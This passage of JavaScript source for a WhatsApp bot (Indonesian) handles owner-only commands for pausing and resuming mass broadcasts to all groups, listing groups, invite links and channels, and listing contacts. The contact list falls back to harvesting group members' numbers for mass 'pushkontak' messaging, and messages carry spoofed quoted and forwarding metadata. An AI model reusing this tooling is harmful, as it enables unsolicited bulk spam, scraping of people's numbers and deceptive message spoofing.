        const jedaBtn = new Button(sock)
        jedaBtn.setTitle('⏸️ 𝗝𝗣𝗠 𝗗𝗜𝗝𝗘𝗗𝗔')
        jedaBtn.setBody(
          `*⏸️ ʙʀᴏᴀᴅᴄᴀꜱᴛ ᴅɪᴊᴇᴅᴀ*\n\n` +
          `*ᴛɪᴘᴇ:* \`${pausedType.toUpperCase()}\`\n` +
          `*ᴘʀᴏɢʀᴇꜱꜱ:* \`${pausedSent}/${pausedTotal}\` ᴛᴇʀᴋɪʀɪᴍ\n\n` +
          `ᴘᴇꜱᴀɴ ʏᴀɴɢ ꜱᴜᴅᴀʜ ᴅɪᴋɪʀɪᴍ ᴛɪᴅᴀᴋ ᴅᴀᴘᴀᴛ ᴅɪᴛᴀʀɪᴋ.\n` +
          `ᴋʟɪᴋ *ꜱᴛᴀʀᴛ* ᴜɴᴛᴜᴋ ʟᴀɴᴊᴜᴛᴋᴀɴ ʙʀᴏᴀᴅᴄᴀꜱᴛ.`
        )
        jedaBtn.setFooter('✦ ᴊᴘᴍ ᴘᴀᴜꜱᴇᴅ')
        jedaBtn.addReply('▶️ 𝗟𝗮𝗻𝗷𝘂𝘁𝗸𝗮𝗻', `${prefix}resumejpm`)
        await jedaBtn.send(jid, { quoted: msg })
        await reactDone()
        break
      }

      // ── resumejpm: lanjutkan broadcast dari posisi terakhir ──

      //---------------------[ RESUMEJPM ] -----------------------\\

      case 'resumejpm': {
        if (!isOwnerMsg) return reply(sock, jid, msgText.ownerOnly, msg)
        if (globalThis._jpmRunning) return reply(sock, jid, '> ⬣ ᴊᴘᴍ ꜱᴇᴅᴀɴɢ ʙᴇʀᴊᴀʟᴀɴ!', msg)

        const resumeTargets = globalThis._jpmPausedTargets
        const resumeText   = globalThis._jpmPausedText
        const resumeQuoted = globalThis._jpmPausedQuoted
        const resumeType   = globalThis._jpmPausedType || 'jpm'

        if (!resumeTargets || resumeTargets.length === 0) {
          return reply(sock, jid, '> ⬣ ᴛɪᴅᴀᴋ ᴀᴅᴀ ꜱᴇꜱɪ ᴊᴘᴍ ʏᴀɴɢ ᴅɪᴊᴇᴅᴀ. ᴍᴜʟᴀɪ ᴅᴇɴɢᴀɴ `' + prefix + 'ᴊᴘᴍ`.', msg)
        }

        const resumeDelay = globalThis._jpmDelay || 2000
        globalThis._jpmRunning = true

        const resumeProgMsg = await sock.sendMessage(jid, {
          text: `\`[▶️] ᴍᴇʟᴀɴᴊᴜᴛᴋᴀɴ ${resumeType.toUpperCase()} — ${resumeTargets.length} ᴛᴀʀɢᴇᴛ ꜱɪꜱᴀ | ᴅᴇʟᴀʏ: ${resumeDelay}ms\``
        }, { quoted: msg })

        let rSent = 0, rFailed = 0
        for (const target of resumeTargets) {
          if (!globalThis._jpmRunning) {
            // Jeda lagi — update sisa targets
            globalThis._jpmPausedTargets = resumeTargets.slice(rSent)
            globalThis._jpmPausedSent = (globalThis._jpmPausedSent || 0) + rSent
            break
          }
          try {
            if (resumeType === 'jpmtag') {
              await sock.sendMessage(target.jid, {
                text: resumeText || '\u200b',
                mentions: target.participants || [],
                contextInfo: { isForwarded: true, forwardingScore: 1, forwardedNewsletterMessageInfo: { newsletterJid: config.channelId, newsletterName: config.channelName, serverMessageId: 143 } }
              })
            } else if (resumeQuoted) {
              const msgType = Object.keys(resumeQuoted).find(k => k !== 'messageContextInfo')
              if (msgType) await sock.sendMessage(target.jid, { forward: { key: { remoteJid: jid, id: 'quoted' }, message: resumeQuoted } })
            } else {
              await sock.sendMessage(target.jid, { text: resumeText, contextInfo: { isForwarded: true, forwardingScore: 999, forwardedNewsletterMessageInfo: { newsletterJid: config.channelId, newsletterName: config.channelName, serverMessageId: 143 } } })
            }
            rSent++
          } catch { rFailed++ }

          if (rSent % 5 === 0) {
            await sock.sendMessage(jid, {
              text: `\`[▶️] ʀᴇꜱᴜᴍᴇ: ${rSent}/${resumeTargets.length} | ❌ ${rFailed} ɢᴀɢᴀʟ\``,
              edit: resumeProgMsg.key
            })
          }
          await new Promise(r => setTimeout(r, resumeDelay))
        }

        globalThis._jpmRunning = false
        if (rSent >= resumeTargets.length) {
          // Selesai semua
          globalThis._jpmPausedTargets = []
          await sock.sendMessage(jid, {
            text: `\`[✅] ᴊᴘᴍ ꜱᴇʟᴇꜱᴀɪ — ${rSent} ᴛᴇʀᴋɪʀɪᴍ | ❌ ${rFailed} ɢᴀɢᴀʟ\``,
            edit: resumeProgMsg.key
          })
        } else {
          await sock.sendMessage(jid, {
            text: `\`[⏸️] ᴅɪᴊᴇᴅᴀ ʟᴀɢɪ — ${rSent} ᴛᴇʀᴋɪʀɪᴍ | ꜱɪꜱᴀ: ${resumeTargets.length - rSent}\``,
            edit: resumeProgMsg.key
          })
        }
        await reactDone()
        break
      }

//---------------------[ LISTGC ] -----------------------\\

case 'listgc': {
    if (!isOwnerMsg) return reply(sock, jid, msgText.ownerOnly, msg)

    let gcData = {}
    try {
        gcData = await sock.groupFetchAllParticipating()
    } catch {
        return reply(sock, jid, '> ❌ *ɢᴀɢᴀʟ ᴀᴍʙɪʟ ᴅᴀᴛᴀ ɢʀᴜᴘ.*', msg)
    }

    const gcEntries = Object.entries(gcData)
    if (gcEntries.length === 0) return reply(sock, jid, '> ⬣ *ʙᴏᴛ ᴛɪᴅᴀᴋ ᴅɪ ɢʀᴜᴘ ᴍᴀɴᴀᴘᴜɴ.*', msg)

    const page = Math.max(1, parseInt(args[0]) || 1)
    const itemsPerPage = 15
    const totalPages = Math.ceil(gcEntries.length / itemsPerPage)

    if (page > totalPages) return reply(sock, jid, `> ❌ *ʜᴀʟᴀᴍᴀɴ ${page} ᴛɪᴅᴀᴋ ᴅɪᴛᴇᴍᴜᴋᴀɴ. ᴛᴏᴛᴀʟ ʜᴀʟᴀᴍᴀɴ: ${totalPages}*`, msg)

    const startIndex = (page - 1) * itemsPerPage
    const endIndex = startIndex + itemsPerPage
    const currentGcEntries = gcEntries.slice(startIndex, endIndex)

    const fakeQuoted = {
        key: { remoteJid: '0@s.whatsapp.net', fromMe: false, id: 'ELYNN_CATALOG', participant: '0@s.whatsapp.net' },
        message: {
            productMessage: {
                product: {
                    productImage: { mimetype: 'image/jpeg', jpegThumbnail: Buffer.alloc(0) },
                    title: '乂 𝗘𝗟𝗬𝗡𝗡 𝗣𝗥𝗜𝗩𝗔𝗧𝗘 𝗕𝗢𝗧 乂',
                    description: '𝗗𝗮𝘀𝗵𝗯𝗼𝗮𝗿𝗱 𝗣𝗲𝗻𝗴𝗲𝗹𝗼𝗹𝗮 𝗚𝗿𝘂𝗽',
                    currencyCode: 'IDR',
                    priceAmount1000: '999999999',
                    retailerId: 'Elynn Network',
                    productImageCount: 1
                },
                businessOwnerJid: '0@s.whatsapp.net'
            }
        }
    }

    let captionText = `乂  *ᴅ ᴀ ꜰ ᴛ ᴀ ʀ   ɢ ʀ ᴜ ᴘ*\n\n`
    captionText += `┌  ✦  *ɪɴꜰᴏʀᴍᴀꜱɪ ʙᴏᴛ*\n`
    captionText += `│  ◦ ᴛᴏᴛᴀʟ ɢʀᴜպ: ${gcEntries.length}\n`
    captionText += `│  ◦ ʜᴀʟᴀᴍᴀɴ: ${page} / ${totalPages}\n`
    captionText += `└  ◦ ᴍᴇɴᴀᴍᴘɪʟᴋᴀɴ: ${startIndex + 1} - ${Math.min(endIndex, gcEntries.length)}\n\n`
    captionText += `ᴋʟɪᴋ ᴛᴏᴍʙᴏʟ ᴅɪ ʙᴀᴡᴀʜ ᴜɴᴛᴜᴋ ᴍᴇʟɪʜᴀᴛ ᴅᴀꜰᴛᴀʀ ɢʀᴜᴘ ᴅᴀɴ ᴍᴇᴍɪʟɪʜ ɢʀᴜᴘ ʏᴀɴɢ ɪɴɢɪɴ ᴅɪᴋᴇʟᴏʟᴀ.`

    const gcBtn = new Button(sock)
    gcBtn.setBody(captionText)
    gcBtn.setFooter('ʙʏ ᴇʟʏɴɴ')
    gcBtn.setContextInfo({
        isForwarded: true,
        forwardingScore: 9999,
        forwardedNewsletterMessageInfo: {
            newsletterJid: config.channelId,
            newsletterName: config.channelName,
            serverMessageId: 143
        }
    })

    gcBtn.setParams({
        bottom_sheet: {
            in_thread_buttons_limit: 2,
            divider_indices: [1, 2, 3, 4, 5, 999],
            list_title: '乂 𝗣𝗜𝗟𝗜𝗛𝗔𝗡 𝗠𝗘𝗡𝗨',
            button_title: '乂 𝗟𝗜𝗛𝗔𝗧 𝗞𝗔𝗧𝗘𝗚𝗢𝗥𝗜'
        }
    })

    gcBtn.addSelection('乂 𝗟𝗜𝗛𝗔𝗧 𝗗𝗔𝗙𝗧𝗔𝗥')

    // Section Daftar Grup
    gcBtn.makeSection(`📋 𝗗𝗔𝗙𝗧𝗔𝗥 𝗚𝗥𝗨𝗣 - 𝗛𝗔𝗟 ${page}`, '𝗔𝗞𝗧𝗜𝗙')
    currentGcEntries.forEach(([gcJid, meta], i) => {
        gcBtn.makeRow(`𝗚𝗿𝘂𝗽 ${startIndex + i + 1}`, `${meta.subject || '𝗧𝗮𝗻𝗽𝗮 𝗡𝗮𝗺𝗮'}`, `𝗜𝗗: ${gcJid}`, `${prefix}infogc ${gcJid}`)
    })

    // Section Navigasi
    if (totalPages > 1) {
        gcBtn.makeSection('🎮 𝗡𝗔𝗩𝗜𝗚𝗔𝗦𝗜 𝗛𝗔𝗟𝗔𝗠𝗔𝗡', '𝗣𝗔𝗚𝗜𝗡𝗔𝗧𝗜𝗢𝗡')
        if (page > 1) gcBtn.makeRow('𝗡𝗮𝘃𝗶𝗴𝗮𝘀𝗶', '⬅️ 𝗛𝗮𝗹𝗮𝗺𝗮𝗻 𝗦𝗲𝗯𝗲𝗹𝘂𝗺𝗻𝘆𝗮', `𝗞𝗲 𝗵𝗮𝗹𝗮𝗺𝗮𝗻 ${page - 1}`, `${prefix}listgc ${page - 1}`)
        if (page < totalPages) gcBtn.makeRow('𝗡𝗮𝘃𝗶𝗴𝗮𝘀𝗶', '➡️ 𝗛𝗮𝗹𝗮𝗺𝗮𝗻 𝗦𝗲𝗹𝗮𝗻𝗷𝘂𝘁𝗻𝘆𝗮', `𝗞𝗲 𝗵𝗮𝗹𝗮𝗺𝗮𝗻 ${page + 1}`, `${prefix}listgc ${page + 1}`)
    }

    // Section Fitur Lain
    gcBtn.makeSection('⚙️ 𝗨𝗧𝗜𝗟𝗜𝗧𝗔𝗦 𝗚𝗟𝗢𝗕𝗔𝗟', '𝗙𝗜𝗧𝗨𝗥')
    gcBtn.makeRow('𝗔𝗸𝘀𝗶 𝗠𝗮𝘀𝘀𝗮𝗹', '📣 𝗕𝗿𝗼𝗮𝗱𝗰𝗮𝘀𝘁 𝗦𝗲𝗺𝘂𝗮 𝗚𝗿𝘂𝗽', '𝗞𝗶𝗿𝗶𝗺 𝗷𝗽𝗺 𝗸𝗲 𝘀𝗲𝗺𝘂𝗮 𝗴𝗿𝘂𝗽', `${prefix}jpm`)
    gcBtn.makeRow('𝗔𝗸𝘀𝗶 𝗠𝗮𝘀𝘀𝗮𝗹', '👥 𝗧𝗮𝗴 𝗦𝗲𝗺𝘂𝗮 𝗔𝗻𝗴𝗴𝗼𝘁𝗮', '𝗞𝗶𝗿𝗶𝗺 𝗷𝗽𝗺 𝘁𝗮𝗴 𝗸𝗲 𝘀𝗲𝗺𝘂𝗮 𝗴𝗿𝘂𝗽', `${prefix}jpmtag`)

    await gcBtn.send(jid, { quoted: fakeQuoted })
    await reactDone()
    break
}

//---------------------[ INFOGC ] -----------------------\\

case 'infogc': {
    if (!isOwnerMsg) return reply(sock, jid, msgText.ownerOnly, msg)

    const targetJid = args[0]
    if (!targetJid) return reply(sock, jid, '> ❌ *ᴍᴀꜱᴜᴋᴋᴀɴ ᴊɪᴅ ɢʀᴜᴘ ʏᴀɴɢ ᴠᴀʟɪᴅ.*', msg)

    let groupMeta = {}
    try {
        groupMeta = await sock.groupMetadata(targetJid)
    } catch {
        return reply(sock, jid, '> ❌ *ɢᴀɢᴀʟ ᴍᴇᴍᴜᴀᴛ ᴅᴀᴛᴀ ɢʀᴜᴘ.*', msg)
    }

    let inviteLink = '𝗧𝗶𝗱𝗮𝗸 𝘁𝗲𝗿𝘀𝗲𝗱𝗶𝗮'
    try {
        const code = await sock.groupInviteCode(targetJid)
        if (code) inviteLink = `https://chat.whatsapp.com/${code}`
    } catch {}

    const ownerParticipant = (
      groupMeta.owner
        ? await findGroupParticipant(sock, groupMeta.participants || [], groupMeta.owner)
        : null
    ) || (groupMeta.participants || []).find(p => p.admin === 'superadmin')
    const ownerRaw = ownerParticipant?.phoneNumber
      || ownerParticipant?.pn
      || ownerParticipant?.participantPn
      || groupMeta.owner
      || ownerParticipant?.id
      || null
    const ownerResolved = ownerRaw ? await normalizeLid(sock, ownerRaw) : null
    const ownerPn = ownerResolved?.endsWith('@s.whatsapp.net') ? ownerResolved : null
    const ownerLabel = ownerPn ? `@${ownerPn.split('@')[0]}` : '𝗡𝗼𝗺𝗼𝗿 𝗧𝗶𝗱𝗮𝗸 𝗧𝗲𝗿𝘀𝗲𝗱𝗶𝗮'

    const fakeQuoted = {
        key: { remoteJid: '0@s.whatsapp.net', fromMe: false, id: 'ELYNN_INFO', participant: '0@s.whatsapp.net' },
        message: {
            productMessage: {
                product: {
                    productImage: { mimetype: 'image/jpeg', jpegThumbnail: Buffer.alloc(0) },
                    title: '乂 𝗚𝗥𝗢𝗨𝗣 𝗜𝗡𝗙𝗢𝗥𝗠𝗔𝗧𝗜𝗢𝗡 乂',
                    description: groupMeta.subject || '𝗧𝗮𝗻𝗽𝗮 𝗡𝗮𝗺𝗮',
                    currencyCode: 'IDR',
                    priceAmount1000: '0',
                    retailerId: 'Elynn System',
                    productImageCount: 1
                },
                businessOwnerJid: '0@s.whatsapp.net'
            }
        }
    }

    let infoText = `乂  *ᴅ ᴇ ᴛ ᴀ ɪ ʟ   ɢ ʀ ᴜ ᴘ*\n\n`
    infoText += `┌  ✦  *ᴍᴇᴛᴀᴅᴀᴛᴀ ᴜᴛᴀᴍᴀ*\n`
    infoText += `│  ◦ ɴᴀᴍᴀ ɢʀᴜᴘ: ${groupMeta.subject || 'ᴛᴀɴᴘᴀ ɴᴀᴍᴀ'}\n`
    infoText += `│  ◦ ɪᴅ ᴊɪᴅ: \`${targetJid}\`\n`
    infoText += `│  ◦ ᴘᴇᴍʙᴜᴀᴛ: ${ownerLabel}\n`
    infoText += `│  ◦ ᴅɪʙᴜᴀᴛ ᴘᴀᴅᴀ: ${groupMeta.creation ? new Date(groupMeta.creation * 1000).toLocaleString('id-ID') : 'ᴛɪᴅᴀᴋ ᴅɪᴋᴇᴛᴀʜᴜɪ'}\n`
    infoText += `└  ◦ ᴛᴏᴛᴀʟ ᴀɴɢɢᴏᴛᴀ: ${groupMeta.participants ? groupMeta.participants.length : 0} ᴘᴇꜱᴇʀᴛᴀ\n\n`
    infoText += `┌  ✦  *ᴛᴀᴜᴛᴀɴ   ᴜɴᴅᴀɴɢᴀɴ*\n`
    infoText += `└  ◦ ᴜʀʟ: ${inviteLink}\n\n`
    infoText += `ɢᴜɴᴀᴋᴀɴ ᴛᴏᴍʙᴏʟ ꜱᴀʟɪɴ ᴅɪ ʙᴀᴡᴀʜ ᴜɴᴛᴜᴋ ᴍᴇɴʏᴀʟɪɴ ɪɴꜰᴏʀᴍᴀꜱɪ ɢʀᴜᴘ ꜱᴇᴄᴀʀᴀ ɪɴꜱᴛᴀɴ.`

    const infoBtn = new Button(sock)
    infoBtn.setBody(infoText)
    infoBtn.setFooter('ʙʏ ᴇʟʏɴɴ')
    infoBtn.setContextInfo({
        isForwarded: true,
        forwardingScore: 999,
        mentionedJid: ownerPn ? [ownerPn] : []
    })

    // Menggunakan Fitur CTA Copy yang ada di rich.js
    infoBtn.addCopy('📋 𝗦𝗮𝗹𝗶𝗻 𝗜𝗗 𝗚𝗿𝘂𝗽', targetJid)
    infoBtn.addCopy('🔗 𝗦𝗮𝗹𝗶𝗻 𝗟𝗶𝗻𝗸 𝗚𝗿𝘂𝗽', inviteLink)

    await infoBtn.send(jid, { quoted: fakeQuoted })
    await reactDone()
    break
}

//---------------------[ LISTKONTAK ] -----------------------\\

case 'listkontak': {
  if (!isOwnerMsg) return reply(sock, jid, msgText.ownerOnly, msg)

  const page = Math.max(1, parseInt(args[0]) || 1)
  const itemsPerPage = 15

  let kontakSumber = '𝗦𝘁𝗼𝗿𝗲 𝗖𝗮𝗰𝗵𝗲'
  let kontakList = []

  const storeContacts = (sock.store && sock.store.contacts) || {}
  kontakList = Object.entries(storeContacts)
    .filter(([k]) => k && k.endsWith('@s.whatsapp.net'))
    .map(([k, v]) => ({ jid: k, name: v?.name || v?.notify || v?.verifiedName || null }))

  if (kontakList.length === 0) {
    kontakSumber = '𝗠𝗲𝗺𝗯𝗲𝗿 𝗚𝗿𝘂𝗽 (𝗙𝗮𝗹𝗹𝗯𝗮𝗰𝗸)'
    const seenJid = new Set()
    try {
      const allGroups = await sock.groupFetchAllParticipating()
      for (const meta of Object.values(allGroups)) {
        for (const p of meta.participants || []) {
          const pJid = p.id
          if (!pJid || !pJid.endsWith('@s.whatsapp.net') || seenJid.has(pJid)) continue
          seenJid.add(pJid)
          kontakList.push({ jid: pJid, name: p.notify || null })
        }
      }
    } catch {}
  }

  if (kontakList.length === 0) {
    return reply(sock, jid, '> ❌ *ᴅᴀᴛᴀ ᴋᴏɴᴛᴀᴋ ᴋᴏꜱᴏɴɢ / ᴛɪᴅᴀᴋ ᴛᴇʀꜱɪᴍᴘᴀɴ*', msg)
  }

  const totalPages = Math.ceil(kontakList.length / itemsPerPage)
  const safePage = Math.min(page, totalPages)
  const startIndex = (safePage - 1) * itemsPerPage
  const endIndex = startIndex + itemsPerPage
  const currentEntries = kontakList.slice(startIndex, endIndex)

  const fakeQuoted = {
    key: {
      remoteJid: '0@s.whatsapp.net',
      fromMe: false,
      id: 'ELYNN_CONTACT_FAKE_QUOTED',
      participant: '0@s.whatsapp.net'
    },
    message: {
      productMessage: {
        product: {
          productImage: {
            mimetype: 'image/jpeg',
            jpegThumbnail: Buffer.alloc(0)
          },
          title: '乂 𝗘𝗟𝗬𝗡𝗡 𝗖𝗢𝗡𝗧𝗔𝗖𝗧 𝗟𝗜𝗦𝗧 乂',
          description: '𝗗𝗮𝘀𝗵𝗯𝗼𝗮𝗿𝗱 𝗗𝗮𝘁𝗮𝗯𝗮𝘀𝗲 𝗞𝗼𝗻𝘁𝗮𝗸 𝗪𝗵𝗮𝘁𝘀𝗔𝗽𝗽',
          currencyCode: 'IDR',
          priceAmount1000: '0',
          retailerId: 'Elynn Network',
          productImageCount: 1
        },
        businessOwnerJid: '0@s.whatsapp.net'
      }
    }
  }

  let kontakBody = `乂  *ᴅᴀꜰᴛᴀʀ ᴋᴏɴᴛᴀᴋ*\n\n`
  kontakBody += `┌  ✦  *ɪɴꜰᴏʀᴍᴀꜱɪ ᴅᴀᴛᴀ*\n`
  kontakBody += `│  ◦ ᴛᴏᴛᴀʟ ᴋᴏɴᴛᴀᴋ: ${kontakList.length} 👤\n`
  kontakBody += `│  ◦ ꜱᴜᴍʙᴇʀ ᴅᴀᴛᴀ: ${kontakSumber}\n`
  kontakBody += `│  ◦ ʜᴀʟᴀᴍᴀɴ: ${safePage} / ${totalPages}\n`
  kontakBody += `└  ◦ ᴍᴇɴᴀᴍᴘɪʟᴋᴀɴ: ${startIndex + 1} - ${Math.min(endIndex, kontakList.length)}\n\n`
  kontakBody += `ᴋʟɪᴋ ᴛᴏᴍʙᴏʟ ᴅɪ ʙᴀᴡᴀʜ ᴜɴᴛᴜᴋ ᴍᴇʟɪʜᴀᴛ ᴅᴀꜰᴛᴀʀ ᴋᴏɴᴛᴀᴋ ᴀᴛᴀᴜ ᴘᴜꜱʜ ᴘᴇꜱᴀɴ ᴋᴇ ᴋᴏɴᴛᴀᴋ.`

  const kontakBtn = new Button(sock)
  kontakBtn.setBody(kontakBody)
  kontakBtn.setFooter('ʙʏ ᴇʟʏɴɴ')
  kontakBtn.setContextInfo({
    isForwarded: true,
    forwardingScore: 9999,
    forwardedNewsletterMessageInfo: {
      newsletterJid: config.channelId,
      newsletterName: config.channelName,
      serverMessageId: 143
    }
  })

  kontakBtn.setParams({
    bottom_sheet: {
      in_thread_buttons_limit: 2,
      divider_indices: [1, 2, 3, 4, 5, 999],
      list_title: '乂 𝗣𝗜𝗟𝗜𝗛𝗔𝗡 𝗠𝗘𝗡𝗨',
      button_title: '乂 𝗟𝗜𝗛𝗔𝗧 𝗞𝗔𝗧𝗘𝗚𝗢𝗥𝗜'
    }
  })

  kontakBtn.addSelection('乂 𝗟𝗜𝗛𝗔𝗧 𝗗𝗔𝗙𝗧𝗔𝗥')

  kontakBtn.makeSection(`📋 𝗗𝗔𝗙𝗧𝗔𝗥 𝗞𝗢𝗡𝗧𝗔𝗞 - 𝗛𝗔𝗟 ${safePage}`, '𝗔𝗞𝗧𝗜𝗙')
  currentEntries.forEach((c, i) => {
    const displayName = c.name || c.jid.split('@')[0]
    kontakBtn.makeRow(`𝗞𝗼𝗻𝘁𝗮𝗸 ${startIndex + i + 1}`, `${displayName}`, `𝗜𝗗: ${c.jid}`, `${prefix}pushkontak2 ${c.jid.split('@')[0]}|`)
  })

  if (totalPages > 1) {
    kontakBtn.makeSection('🎮 𝗡𝗔𝗩𝗜𝗚𝗔𝗦𝗜 𝗛𝗔𝗟𝗔𝗠𝗔𝗡', '𝗣𝗔𝗚𝗜𝗡𝗔𝗧𝗜𝗢𝗡')
    if (safePage > 1) kontakBtn.makeRow('𝗡𝗮𝘃𝗶𝗴𝗮𝘀𝗶', '⬅️ 𝗛𝗮𝗹𝗮𝗺𝗮𝗻 𝗦𝗲𝗯𝗲𝗹𝘂𝗺𝗻𝘆𝗮', `𝗞𝗲 𝗵𝗮𝗹𝗮𝗺𝗮𝗻 ${safePage - 1}`, `${prefix}listkontak ${safePage - 1}`)
    if (safePage < totalPages) kontakBtn.makeRow('𝗡𝗮𝘃𝗶𝗴𝗮𝘀𝗶', '➡️ 𝗛𝗮𝗹𝗮𝗺𝗮𝗻 𝗦𝗲𝗹𝗮𝗻𝗷𝘂𝘁𝗻𝘆𝗮', `𝗞𝗲 𝗵𝗮𝗹𝗮𝗺𝗮𝗻 ${safePage + 1}`, `${prefix}listkontak ${safePage + 1}`)
  }

  kontakBtn.makeSection('⚙️ 𝗨𝗧𝗜𝗟𝗜𝗧𝗔𝗦 𝗞𝗢𝗡𝗧𝗔𝗞', '𝗙𝗜𝗧𝗨𝗥')
  kontakBtn.makeRow('𝗔𝗸𝘀𝗶 𝗖𝗲𝗽𝗮𝘁', '🎯 𝗣𝘂𝘀𝗵𝗸𝗼𝗻𝘁𝗮𝗸 𝗸𝗲 𝗠𝗲𝗺𝗯𝗲𝗿 𝗚𝗿𝘂𝗽', '𝗕𝗿𝗼𝗮𝗱𝗰𝗮𝘀𝘁 𝗹𝗮𝗻𝗴𝘀𝘂𝗻𝗴 𝗸𝗲 𝗺𝗲𝗺𝗯𝗲𝗿 𝗴𝗿𝘂𝗽 𝗶𝗻𝗶', `${prefix}pushkontak`)
  kontakBtn.makeRow('𝗔𝗸𝘀𝗶 𝗖𝗲𝗽𝗮𝘁', '📨 𝗣𝘂𝘀𝗵𝗸𝗼𝗻𝘁𝗮𝗸 𝗣𝗿𝗶𝘃𝗮𝘁𝗲', '𝗞𝗶𝗿𝗶𝗺 𝗽𝗲𝘀𝗮𝗻 𝗽𝗿𝗶𝘃𝗮𝘁𝗲 𝗸𝗲 𝟭 𝘁𝗮𝗿𝗴𝗲𝘁', `${prefix}pushkontak2`)

  await kontakBtn.send(jid, { quoted: fakeQuoted })
  await reactDone()
  break
}

// ── listchannel: tampilkan daftar channel real dari akun bot ──

      //---------------------[ LISTCHANNEL ] -----------------------\\

      case 'listchannel': {
        if (!isOwnerMsg) return reply(sock, jid, msgText.ownerOnly, msg)

        // Fetch semua channel yang difollow akun bot (data asli dari WA, bukan settings.js)
        let realChannels = []
        try {
          const subscribed = await sock.newsletterSubscribed()
          const newsletters = Array.isArray(subscribed) ? subscribed : (subscribed?.newsletters || subscribed?.result || [])
          realChannels = newsletters.map(n => ({
            id: n.id || n.thread_metadata?.id || '',
            name: n.name || n.thread_metadata?.name?.text || n.id || 'Unknown'
          })).filter(n => n.id)
        } catch {}

        // Fallback: coba newsletterMetadata satu channel dari config
        if (realChannels.length === 0) {
          try {
            const meta = await sock.newsletterMetadata('jid', config.channelId)
            if (meta?.id) realChannels.push({
              id: meta.id,
              name: meta.name || meta.thread_metadata?.name?.text || config.channelName
            })
          } catch {}
        }

        // Fallback akhir: pakai data settings.js
        if (realChannels.length === 0) {
          realChannels.push({ id: config.channelId, name: config.channelName })
        }

        const chBtn = new Button(sock)
        chBtn.setTitle(`📡 𝗟𝗜𝗦𝗧 𝗖𝗛𝗔𝗡𝗡𝗘𝗟 (${realChannels.length})`)
        let chBody = `*📡 ᴅᴀꜰᴛᴀʀ ᴄʜᴀɴɴᴇʟ*\n\n`
        realChannels.forEach((ch, i) => {
          chBody += `*${i + 1}. ${ch.name}*\n\`${ch.id}\`\n\n`
        })
        chBody += `*ᴋɪʀɪᴍ ᴘᴇꜱᴀɴ ᴋᴇ ᴄʜᴀɴɴᴇʟ:*\n\`${prefix}jpmch <pesan>\``
        chBtn.setBody(chBody.trim())
        chBtn.setFooter(`✦ ᴛᴏᴛᴀʟ: ${realChannels.length} ᴄʜᴀɴɴᴇʟ`)
        if (realChannels.length === 1) {
          chBtn.addUrl('📺 𝗟𝗶𝗵𝗮𝘁 𝗖𝗵𝗮𝗻𝗻𝗲𝗹', `https://whatsapp.com/channel/${realChannels[0].id.split('@')[0]}`)
          chBtn.addCopy('📋 𝗦𝗮𝗹𝗶𝗻 𝗝𝗜𝗗', realChannels[0].id)
          chBtn.addReply('📣 𝗞𝗶𝗿𝗶𝗺 𝗸𝗲 𝗖𝗵𝗮𝗻𝗻𝗲𝗹', `${prefix}jpmch`)
        } else {
          chBtn.addReply('📣 𝗞𝗶𝗿𝗶𝗺 𝗸𝗲 𝗖𝗵𝗮𝗻𝗻𝗲𝗹', `${prefix}jpmch`)
        }
        await chBtn.send(jid, { quoted: msg })
        await reactDone()
        break
      }

      // ── addch: follow channel by JID or link ──

      //---------------------[ ADDCH ] -----------------------\\

      case 'addch': {
        if (!isOwnerMsg) return reply(sock, jid, msgText.ownerOnly, msg)

        const addchRaw = text?.trim()
        if (!addchRaw) {
          return reply(sock, jid,
            `*📡 ᴄᴀʀᴀ ᴀᴅᴅᴄʜ*\n\n` +
            `*ᴘᴀᴋᴀɪ ᴊɪᴅ:*\n\`${prefix}addch 120363...\`\n\n` +
            `*ᴘᴀᴋᴀɪ ʟɪɴᴋ:*\n\`${prefix}addch https://whatsapp.com/channel/xxx\`\n\n` +
            `_ʙᴏᴛ ᴀᴋᴀɴ ꜰᴏʟʟᴏᴡ ᴄʜᴀɴɴᴇʟ ᴛᴇʀꜱᴇʙᴜᴛ_`,
            msg)
        }

        // Parse input: bisa link atau JID langsung
        let addchJid = addchRaw
        const linkMatch = addchRaw.match(/whatsapp\.com\/channel\/([A-Za-z0-9_-]+)/)
        if (linkMatch) {
          // Dari link: resolve dulu pakai newsletterMetadata dengan type 'invite'
          const inviteKey = linkMatch[1]
          try {
            const meta = await sock.newsletterMetadata('invite', inviteKey)
            if (!meta?.id) throw new Error('Channel tidak ditemukan')
            addchJid = meta.id
          } catch (e) {
            return reply(sock, jid, `\`[❌] Gagal resolve link: ${e.message}\``, msg)
          }
        } else if (!addchRaw.includes('@newsletter')) {
          // Coba tambah suffix kalau pure ID
          addchJid = `${addchRaw}@newsletter`
        }

        // Fetch info dulu biar tau nama channelnya
        let addchName = addchJid
        try {
          const meta = await sock.newsletterMetadata('jid', addchJid)
          addchName = meta?.name || meta?.thread_metadata?.name?.text || addchJid
        } catch {}

        // Follow channel
        try {
          await sock.newsletterFollow(addchJid)
          const addchBtn = new Button(sock)
          addchBtn.setTitle('✅ 𝗖𝗛𝗔𝗡𝗡𝗘𝗟 𝗗𝗜𝗧𝗔𝗠𝗕𝗔𝗛𝗞𝗔𝗡')
          addchBtn.setBody(
            `*✅ ʙᴇʀʜᴀꜱɪʟ ꜰᴏʟʟᴏᴡ ᴄʜᴀɴɴᴇʟ*\n\n` +
            `*ɴᴀᴍᴀ:* ${addchName}\n` +
            `*ᴊɪᴅ:* \`${addchJid}\`\n\n` +
            `ᴄʜᴀɴɴᴇʟ ꜱᴜᴅᴀʜ ʙɪꜱᴀ ᴅɪᴘᴀᴋᴀɪ ᴜɴᴛᴜᴋ \`${prefix}jpmch\``
          )
          addchBtn.setFooter('✦ ᴇʟʏɴɴ ᴄʜᴀɴɴᴇʟ')
          addchBtn.addUrl('📺 𝗟𝗶𝗵𝗮𝘁 𝗖𝗵𝗮𝗻𝗻𝗲𝗹', `https://whatsapp.com/channel/${addchJid.split('@')[0]}`)
          addchBtn.addReply('📡 𝗟𝗶𝘀𝘁 𝗖𝗵𝗮𝗻𝗻𝗲𝗹', `${prefix}listch`)
          await addchBtn.send(jid, { quoted: msg })
        } catch (e) {
          return reply(sock, jid, `\`[❌] Gagal follow channel: ${e.message}\``, msg)
        }

        await reactDone()
        break
      }

      // ── admdch: unfollow/hapus channel by JID or link ──

      //---------------------[ ADMDCH ] -----------------------\\

      case 'admdch': {
        if (!isOwnerMsg) return reply(sock, jid, msgText.ownerOnly, msg)

        const dchRaw = text?.trim()
        if (!dchRaw) {
          // Tampil list channel dulu biar bisa pilih
          let dchChannels = []
          try {
            const subscribed = await sock.newsletterSubscribed()
            const newsletters = Array.isArray(subscribed) ? subscribed : (subscribed?.newsletters || subscribed?.result || [])
